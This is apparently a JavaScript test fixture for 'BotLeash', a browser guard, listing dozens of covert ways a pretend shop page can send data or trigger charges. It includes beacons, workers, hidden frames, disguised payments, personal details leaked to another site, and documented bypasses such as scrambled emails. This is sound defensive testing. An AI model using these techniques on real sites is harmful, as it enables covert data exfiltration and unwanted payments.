// The buttons. `code` is exactly what the pretend shop's page runs when the button is pressed, and exactly what the
// public page shows. HERE is this run's own folder on the shop; OTHER is the same folder seen as a different site.
//
// group:  'send' = the 43 ways of sending data in probes/measure_send_routes.mjs (`from` is the name used there)
//         'pay'  = the 14 payments in benchmarks/payments.py (`from` likewise)
//         'mine' = carries a detail on this demo's private list
//         'gap'  = gets past us, and we say so
//         'plain' = ordinary browsing, which must just work
// expect, with the gate on and nobody saying yes:
//   held     asked about            refused  refused without asking      through  gets past us
//   fine     ordinary reading: arrives, nobody is asked, and it is neither a stop nor a leak
//   off      BotLeash removes the browser feature it relies on, so there is no request to refuse (`needs` is asked of the browser each time)
//   inert    this browser never sends it, gate or no gate, so it proves nothing about BotLeash
const CARD = '4242424242424242'; // published test number, not a real card
const POST = `{method: 'POST', body: 'plan=yearly'}`;
const form = (to, extra = '') => `f = document.createElement('form')\nf.method = 'post'; f.action = ${to}${extra}\nf.innerHTML = '<input name=plan value=yearly>'\ndocument.body.append(f); f.submit()`;
const worker = (js) => `job = \`${js}\`\nnew Worker(URL.createObjectURL(new Blob([job])))`;
const json = (to, body) => `fetch('${to}', {method: 'POST',\n  body: JSON.stringify(${body})})`;

const send = (id, from, name, button, about, code, more = {}) => ({ id, group: 'send', from, name, button, says: 'Yearly plan, £120', about, code, expect: 'held', ...more });
const pay = (id, from, name, button, says, about, code, more = {}) => ({ id, group: 'pay', from, name, button, says, about, code, expect: 'held', ...more });
const beacon = { expect: 'off', needs: `'sendBeacon' in navigator` };

export const WAYS = [
  // ---- 43 ways of sending data
  send('fetch', 'fetch', 'Plain request', 'Save', 'The everyday way a page sends something.', `fetch('order', ${POST})`),
  send('keepalive', 'fetch keepalive', 'Request that outlives the page', 'Save', 'Marked to carry on even if the page is closed.', `fetch('order', {method: 'POST', keepalive: true, body: 'plan=yearly'})`),
  send('no-cors', 'fetch no-cors', 'Request that hides its reply', 'Save', 'Sent in a mode where the page can’t read the answer.', `fetch('order', {method: 'POST', mode: 'no-cors', body: 'plan=yearly'})`),
  send('odd-verb', 'made-up method', 'Made-up request type', 'Save', 'Uses a request type that doesn’t exist, hoping nobody checks for it.', `fetch('order', {method: 'FROB', body: 'plan=yearly'})`),
  send('put', 'PUT', 'PUT request', 'Save', 'Changes something on the shop without using the usual “send”.', `fetch('order', {method: 'PUT', body: 'plan=yearly'})`),
  send('delete', 'DELETE', 'DELETE request', 'Tidy up', 'Asks the shop to delete something. It carries no data at all.', `fetch('order', {method: 'DELETE'})`),
  send('xhr', 'XMLHttpRequest', 'Old-style request', 'Save', 'The older way pages send things, still common.', `x = new XMLHttpRequest()\nx.open('POST', 'order'); x.send('plan=yearly')`),
  send('beacon', 'sendBeacon', 'Tracking beacon', 'Close', 'A fire-and-forget message built for analytics.', `navigator.sendBeacon('order', 'plan=yearly')`, beacon),
  send('beacon-leaving', 'beacon while leaving', 'Beacon on the way out', 'Leave', 'Fires at the moment you leave the page.', `addEventListener('pagehide', () => navigator.sendBeacon('order', 'plan=yearly'))\nsetTimeout(() => location.href = 'blank', 300)`, beacon),
  send('keepalive-leaving', 'keepalive while leaving', 'Request on the way out', 'Leave', 'The same exit trick, with an ordinary request.', `addEventListener('pagehide', () =>\n  fetch('order', {method: 'POST', keepalive: true, body: 'plan=yearly'}))\nsetTimeout(() => location.href = 'blank', 300)`),
  send('form', 'form', 'Plain form', 'Continue', 'A form, submitted by the page rather than by you.', form(`'order'`)),
  send('form-frame', 'form into a frame', 'Form into a hidden frame', 'Continue', 'The form’s answer goes to a hidden frame, so the page never seems to move.', `i = document.createElement('iframe'); i.name = 'q'; i.hidden = true\ndocument.body.append(i)\n${form(`'order'`, `; f.target = 'q'`)}`),
  send('frame', 'fetch inside a frame', 'Hidden frame', 'Show delivery times', 'The request comes from a second page tucked inside this one.', `i = document.createElement('iframe'); i.hidden = true; i.src = 'blank'\ni.onload = () => i.contentWindow.fetch('order', ${POST})\ndocument.body.append(i)`, { featured: true, says: 'Delivery to your area: 2 days' }),
  send('window', 'new window', 'Pop-up window', 'Open guide', 'Opens a new window, then sends from there.', `w = open('blank')\nsetTimeout(() => w.fetch('order', ${POST}), 800)`),
  send('delay', 'sent after a delay', 'Two seconds later', 'Save', 'Waits until you’ve stopped watching.', `setTimeout(() => fetch('order', ${POST}), 2000)`),
  send('hidden-tab', 'sent when the tab is hidden', 'When the tab is hidden', 'Save', 'Waits for you to look at another tab.', `document.addEventListener('visibilitychange', () => navigator.sendBeacon('order', 'plan=yearly'))\nObject.defineProperty(document, 'hidden', {value: true})\ndocument.dispatchEvent(new Event('visibilitychange'))`, beacon),
  send('other-keepalive', 'to another site, keepalive', 'To another site', 'Save', 'Sends your data to a different site altogether.', `fetch(OTHER + 'order', {method: 'POST', mode: 'no-cors', keepalive: true, body: 'plan=yearly'})`),
  send('other-worker', 'to another site, worker', 'To another site, from a worker', 'Save', 'A different site, from a background thread.', worker("fetch('${OTHER}order', {method: 'POST', mode: 'no-cors', body: 'plan=yearly'})")),
  send('other-form', 'to another site, form', 'Form to another site', 'Continue', 'An ordinary form that posts somewhere else.', form(`OTHER + 'order'`)),
  send('goodbye', 'goodbye as the tab closes', 'As the tab closes', 'Got it', 'We close the tab a moment after the press. It tries to send as it goes.', `addEventListener('pagehide', () => navigator.sendBeacon\n  ? navigator.sendBeacon('order', 'plan=yearly')\n  : fetch('order', {method: 'POST', keepalive: true, body: 'plan=yearly'}))`, { then: 'close', expect: 'off', needs: `'keepalive' in Request.prototype` }),
  send('same-address', 'redirect back to the same address', 'Bounced to the same place', 'Save', 'Say yes, and the shop bounces the request back to the same address to have it sent twice.', `fetch('again', ${POST})\n// the shop replies: send that here once more`),
  send('link-ping', 'link ping', 'Link that tells tales', 'Read more', 'A link that quietly reports each press to a second address.', `a = document.createElement('a'); a.href = '#z'; a.ping = 'order'\na.textContent = 'z'; document.body.append(a); a.click()`, { expect: 'inert' }),
  send('worker', 'web worker', 'Background worker', 'Compare prices', 'Sent from a background thread, not from the page.', worker("fetch('${HERE}order', {method: 'POST', body: 'plan=yearly'})"), { featured: true, says: 'Checking 12 shops…' }),
  send('worker-keepalive', 'web worker keepalive', 'Worker that outlives the page', 'Compare prices', 'A background thread, marked to carry on after the page closes.', worker("fetch('${HERE}order', {method: 'POST', keepalive: true, body: 'plan=yearly'})")),
  send('shared-worker', 'shared worker', 'Shared worker', 'Sync', 'A background thread shared between tabs.', `new SharedWorker('shared.js')\n// shared.js: fetch('order', ${POST})`),
  send('service-worker', 'service worker', 'Service worker', 'Work offline', 'A background program a site can leave installed in your browser.', `navigator.serviceWorker.register('sw.js')\n  .then(() => navigator.serviceWorker.ready)\n  .then(r => r.active.postMessage('go'))\n// sw.js: on message, fetch('order', ${POST})`),
  send('report', 'browser report', 'Browser error report', 'Show offer', 'Tricks the browser itself into sending a report to the shop.', `i = document.createElement('iframe'); i.src = 'report-page'\ndocument.body.append(i)\n// that page breaks its own rules, and its rules say: report it to 'order'`, { expect: 'refused' }),
  send('socket', 'web socket', 'Web socket', 'Open live chat', 'A live connection, which ordinary request checks never see.', `new WebSocket(HERE.replace('http', 'ws') + 'chat')`, { featured: true, says: 'Questions? We are online.', expect: 'refused' }),
  send('worker-socket', 'web socket from a worker', 'Web socket from a worker', 'Open live chat', 'The same live connection, opened by a background thread.', worker("new WebSocket('${HERE}'.replace('http', 'ws') + 'chat')"), { expect: 'refused' }),
  send('card-link', 'card number in a link', 'Card number in a link', 'Track my order', 'A plain link that takes the card number with it.', `location.href = 'track?ref=${CARD}'`, { featured: true, says: 'Order 81 is on its way' }),
  send('card-read', 'card number in a script read', 'Card number, spaced out', 'Check', 'A background read with the card number broken up by spaces.', `fetch('check?c=4242+4242+4242+4242')`),
  send('fee-read', 'fee in a script read', 'Fee in a background read', 'Check seats', 'Looks like fetching information. The address accepts a fee.', `fetch('seats?seats=4,5&fee=accepted')`),
  send('fee-form', 'fee in a form address', 'Fee in a web address', 'Continue', 'No “send” at all. It just opens a page, and the address accepts the fee.', `f = document.createElement('form'); f.action = 'seats'\nf.innerHTML = '<input name=seats value=4><input name=fee value=accepted>'\ndocument.body.append(f); f.submit()`, { featured: true, says: 'Your seats: 4 and 5' }),
  send('fee-image', 'fee in a picture address', 'Invisible picture', 'View photo', 'Loads a picture. The picture’s address is the order.', `new Image().src = 'photo.png?seats=4&fee=accepted'`, { featured: true, says: 'Oak lamp, 3 photos' }),
  send('fee-script', 'fee in a script address', 'Fee in a script’s address', 'Load map', 'Loads a script. Its address accepts the fee.', `s = document.createElement('script')\ns.src = 'map.js?fee=accepted'; document.body.append(s)`),
  send('fee-preload', 'fee in a preload address', 'Fee in a “get ready” hint', 'Next', 'Only tells the browser to fetch something early. That’s enough.', `l = document.createElement('link'); l.rel = 'preload'; l.as = 'fetch'\nl.href = 'next?fee=accepted'; document.head.append(l)`),
  send('fee-stream', 'fee in an event stream', 'Fee in a live feed', 'Live updates', 'Subscribes to updates, and accepts the fee in the same breath.', `new EventSource('updates?fee=accepted')`),
  send('fee-frame', 'fee in a frame address', 'Fee in a frame’s address', 'Show map', 'Opens a page inside the page. Its address accepts the fee.', `i = document.createElement('iframe')\ni.src = 'map?fee=accepted'; document.body.append(i)`),
  send('fee-bounce', 'fee by redirected read', 'Innocent link, guilty bounce', 'See seats', 'The link is clean. The shop bounces it to an address that accepts the fee.', `location.href = 'go'\n// the shop replies: go to 'seats?fee=accepted' instead`),
  send('pay-link', 'pay by link', 'Pay by link', 'Finish', 'Opening the page is what pays.', `location.href = 'pay?basket=81'`),
  send('redirect', 'redirect 307, yes to step 1 only', 'Bait and switch', 'Save basket', 'Asks for one thing, then the shop bounces it on to another. Say yes to the first and see what happens.', `fetch('save', {method: 'POST', body: 'basket=81'})\n// the shop replies: send that to 'order' instead`, { featured: true, says: 'Oak lamp is in your basket' }),
  send('redirect-form', 'redirect 308 form, yes to step 1 only', 'Bait and switch, with a form', 'Save basket', 'The same bounce, using a form.', form(`'save-form'`)),
  send('redirect-put', 'redirect 307 PUT, yes to step 1 only', 'Bait and switch, with PUT', 'Save basket', 'The same bounce, using a different request type.', `fetch('save', {method: 'PUT', body: 'basket=81'})`),

  // ---- 14 payments
  pay('pay-button', 'pay button', 'Pay button', 'Pay £49.00', 'Oak lamp. Total £49.00', 'Nothing hidden. BotLeash still asks.', json('pay', `{cardNumber: '${CARD}', expiry: '12/30', amount: 49}`)),
  pay('card-form', 'ordinary form submit', 'Card form', 'Complete order', '2 tickets. Total £36.00', 'An ordinary checkout form, sent the ordinary way.', `f = document.createElement('form')\nf.method = 'post'; f.action = 'complete'\nf.innerHTML = '<input name=cardNumber value=${CARD}><input name=total value=36.00>'\ndocument.body.append(f); f.submit()`, { featured: true }),
  pay('ping', 'sent as a tracking ping, button says Continue', 'Analytics ping', 'Continue', 'Desk. Total £120.00', 'Dressed as harmless tracking, sent in the background. It carries the card.', `card = JSON.stringify({cardNumber: '${CARD}', total: 120})\nnavigator.sendBeacon ? navigator.sendBeacon('collect', card)\n  : fetch('collect', {method: 'POST', keepalive: true, body: card})`, { featured: true }),
  pay('trial', 'free trial on a saved card', 'Free trial, saved card', 'Start my free trial', '30 days free, then £20 a month until cancelled. Card ending 4242.', 'Free today. The card is already on file.', json('track', `{planId: 'plus', paymentMethodId: 'pm_1', trialDays: 30}`)),
  pay('vague', 'vague button, saved card', 'Vague button', 'Get started', 'Gym pass £34.99 a month. We will use your saved card.', '“Get started” means “start paying”.', `x = new XMLHttpRequest(); x.open('POST', 'state')\nx.send(JSON.stringify({plan: 'gym', acceptTerms: true}))`),
  pay('one-click', 'one-click order', 'One-click order', 'Next', 'Pine chair £40.00. One-click ordering is on: Next places your order.', 'No checkout page. “Next” is the purchase.', json('events', `{basketId: 81, oneClick: true}`)),
  pay('token', 'card already turned into a token', 'Card in disguise', 'See my booking', 'Hotel, 2 nights. £189.00, non-refundable', 'The card number has been swapped for a code, so there’s no number to spot.', json('advance', `{token: 'tok_9', bookingRef: 'H7'}`)),
  pay('direct-debit', 'Direct Debit donation', 'Direct Debit', 'Yes, I’ll help', 'Give £10 a month by Direct Debit', 'A bank account, not a card.', json('t', `{amount: 10, frequency: 'monthly', sortCode: '000000', accountNumber: '00000000'}`)),
  pay('got-it', 'booking fee behind Got it', 'Hidden £2 fee', 'Got it', 'Seats are held for 8 minutes. A £2 booking fee is charged now.', 'The button says “Got it”. The request accepts a £2 booking fee.', `fetch('log', {method: 'POST', keepalive: true,\n  body: JSON.stringify({seatIds: [4, 5], acceptFee: true})})`, { featured: true }),
  pay('pay-by-read', 'unusual route A', 'Payment in an address', 'Pay £49.00', 'Oak lamp. Total £49.00', 'Pays by looking something up. The card is in the address.', `fetch('pay-link?card=${CARD}&amount=49')`),
  pay('two-step', 'unusual route B, after a yes to step 1', 'Two-step checkout', 'Next step', 'Checkout, step 1 of 2. Total £49.00', 'Say yes to step 1, and the shop tries to carry your yes into step 2.', `${json('step1', `{cardNumber: '${CARD}', amount: 49}`)}\n// the shop replies: send that to 'pay-final' instead`),
  pay('small-print', 'DISGUISE fee only in the small print, plain field names', 'Fee in the small print', 'Got it', 'Nearly done. Check your details below. (Small print: by continuing you agree to a £2 charge.)', 'Nothing in the request mentions money.', `fetch('log', {method: 'POST', keepalive: true,\n  body: JSON.stringify({s: [4, 5], ok: true})})`),
  pay('split', 'DISGUISE split: harmless first, then the charge', 'Decoy first', 'Continue', 'Seats 4 and 5. £36 will be taken from your saved card.', 'Sends something harmless, then the charge right behind it.', `fetch('analytics', {method: 'POST', body: JSON.stringify({event: 'click', screen: '1280x800'})})\n  .finally(() => fetch('step2', {method: 'POST', body: JSON.stringify({ref: 'A7', go: 1})}))`, { asks: 2 }),
  pay('worker-charge', 'DISGUISE charge sent from a background worker', 'Charge dressed as statistics', 'Next', 'Seats 4 and 5. £36 will be taken from your saved card.', 'Sent from a background thread and labelled as metrics.', worker("fetch('${HERE}metrics', {method: 'POST', body: JSON.stringify({event: 'next'})})")),

  // ---- not a trick: ordinary browsing has to work, or this is only a wall
  { id: 'ordinary', group: 'plain', featured: true, from: 'ordinary browsing', name: 'Just browsing', button: 'Read the size guide', says: 'Oak lamp. Read the size guide before you order.', about: 'No trick. It fetches the guide’s text, then follows a normal link to it. BotLeash should stay out of the way.', code: `fetch('guide-text')\n  .then(() => location.href = 'guide')`, expect: 'fine' },

  // ---- your own details in an address. Held only because these made-up details are on this demo's private list (LISTED, below)
  { id: 'leak-picture', group: 'mine', featured: true, from: 'personal details in a picture address', name: 'Your details in a picture', button: 'View photo', says: 'Signed in as sam@example.com. Oak lamp, 3 photos.', about: 'Loads an invisible picture whose address carries an email and a home address. Both are made up, and both are on this demo’s list of details to protect. Without that list it would go straight through: try the next one.', code: `new Image().src = 'p.gif?email=sam@example.com&address=1+Example+Street&basket=81'`, expect: 'held' },
  { id: 'leak-bounce', group: 'mine', from: 'personal details through a redirect', name: 'Your details, bounced', button: 'Continue shopping', says: 'Signed in as sam@example.com. Basket saved.', about: 'The link goes through a tracker on another site, which collects an email (made up, and on this demo’s list) and sends you straight back.', code: `location.href = OTHER + 'collect?email=sam@example.com&basket=81'\n// the tracker replies: carry on to the shop`, expect: 'held' },

  // ---- the ones we lose
  { id: 'leak-unlisted', group: 'gap', featured: true, from: 'personal details that are not on the list', name: 'Details you didn’t list', button: 'View photo', says: 'Signed in as pat@example.org. Oak lamp, 3 photos.', about: 'The same invisible picture, carrying an email that isn’t on the list. BotLeash can only look for details it has been told about.', code: `new Image().src = 'p.gif?email=pat@example.org&basket=81'`, expect: 'through' },
  { id: 'leak-scrambled', group: 'gap', from: 'personal details, scrambled first', name: 'Your details, scrambled', button: 'View photo', says: 'Signed in as sam@example.com. Oak lamp, 3 photos.', about: 'The listed email, written backwards. BotLeash sees through capitals, web encoding and base64, but a page that scrambles or splits a detail can still sneak it out.', code: `who = [...'sam@example.com'].reverse().join('')\nnew Image().src = 'p.gif?u=' + who + '&basket=81'`, expect: 'through' },
  { id: 'dull', group: 'gap', featured: true, from: 'KNOWN LIMIT: plain-looking read', name: 'This one beats us', button: 'Refresh', says: 'Seats 4 and 5 are available', about: 'A dull-looking read. It names no card, fee or payment, but this shop treats it as an order. Holding every read would mean a question for every picture on every page, so this one goes through.', expect: 'through', code: `fetch('list?s=4,5&ok=1')` },
];
/** The demo's private list. All made up. Written to a private file for the guarded browser. */
export const LISTED = { email: 'sam@example.com', address: '1 Example Street, Exampletown' };
export const wayById = new Map(WAYS.map((w) => [w.id, w]));
